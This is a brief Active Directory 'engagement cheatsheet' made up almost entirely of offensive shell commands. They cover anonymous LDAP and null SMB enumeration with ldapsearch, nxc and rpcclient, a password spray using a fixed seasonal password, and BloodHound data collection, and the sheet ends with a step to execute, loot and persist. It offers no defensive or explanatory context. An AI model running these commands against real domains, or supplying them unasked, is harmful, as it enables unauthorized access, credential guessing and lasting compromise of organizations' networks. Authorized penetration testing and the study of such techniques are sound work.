# Engagement Cheatsheet

```bash
# 1. Anonymous LDAP enum (no creds)
ldapsearch -x -H ldap://dc -s base -b "" "(objectclass=*)"
nxc ldap dc -u '' -p '' --users

# 2. Null SMB session
nxc smb dc -u '' -p '' --shares
impacket-rpcclient -U '' dc -no-pass

# 3. Password spray (low and slow)
nxc smb dc -u users.txt -p 'Winter2025!' --continue-on-success

# 4. Once authed: full enum + BloodHound
bloodhound-python -d corp.local -u user -p pass -ns dc -c All --zip

# 5. Identify attack path → execute → loot → persist
```

---
